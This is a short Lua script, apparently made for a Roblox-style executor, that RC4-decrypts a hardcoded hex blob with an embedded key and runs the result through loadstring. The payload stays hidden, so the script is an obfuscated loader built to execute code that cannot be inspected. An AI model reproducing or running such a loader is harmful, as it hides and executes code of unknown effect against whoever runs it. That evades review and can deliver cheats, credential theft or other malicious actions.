--[[ ⚓ El Capitan on top ]]
local k="134660c051df28e8d292aeb7c6f811dd1f0d49b421fc01bfad0a7f6acfdeeb7a"
local d="b8d67658b1e4aad1666e7c71a45a43129ec1170dedb0400798e6a3e744df6523692a368be3a08cd903f4c7febf6e579af152996eaa8d5eb7089e0acc7968cc83486d1a315d2bce84e419a7d907210f76b7ac64276a1018cd5788e52df67eac7308ec24f92198f58059ee116d58e8eaa55e44a3b32cf6af109679361177bf4296f43d7767b94392361191c2f3b236229d2ff8bcd618f227ecff5cb2f5f5b3ce12f1ceba813b17f5d78baa4c18e2943128f3b8295ad32bc9d9d55cc8893ef603fc9c521f3898549931867ff3295dbb629a52d93824201a39e0b5f48cc44a77f5775108c47d4e7048901a1cf2d77a939a1104e2fb95b9940fe50b836ef86af050e576df29b28b2d4b83eccbc8b27b53510110d0239da273be9d6aa3bd1f8eb420267a18652cf2003516611db8e8f320e45c28ed7a5a9d6bfa4a18f49229a916117c3b1a593f6bfa00ae6aa34d9aa7caec0631b82d6b2a9c916dfa84a398fd997c4f87fd29d64457fe3e2f031288ffd92b0dc621ab5d625cd3534c0aec32f4bd95bb4f3b1914dc8e09d1b1ca8ded5dff815089958b5f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
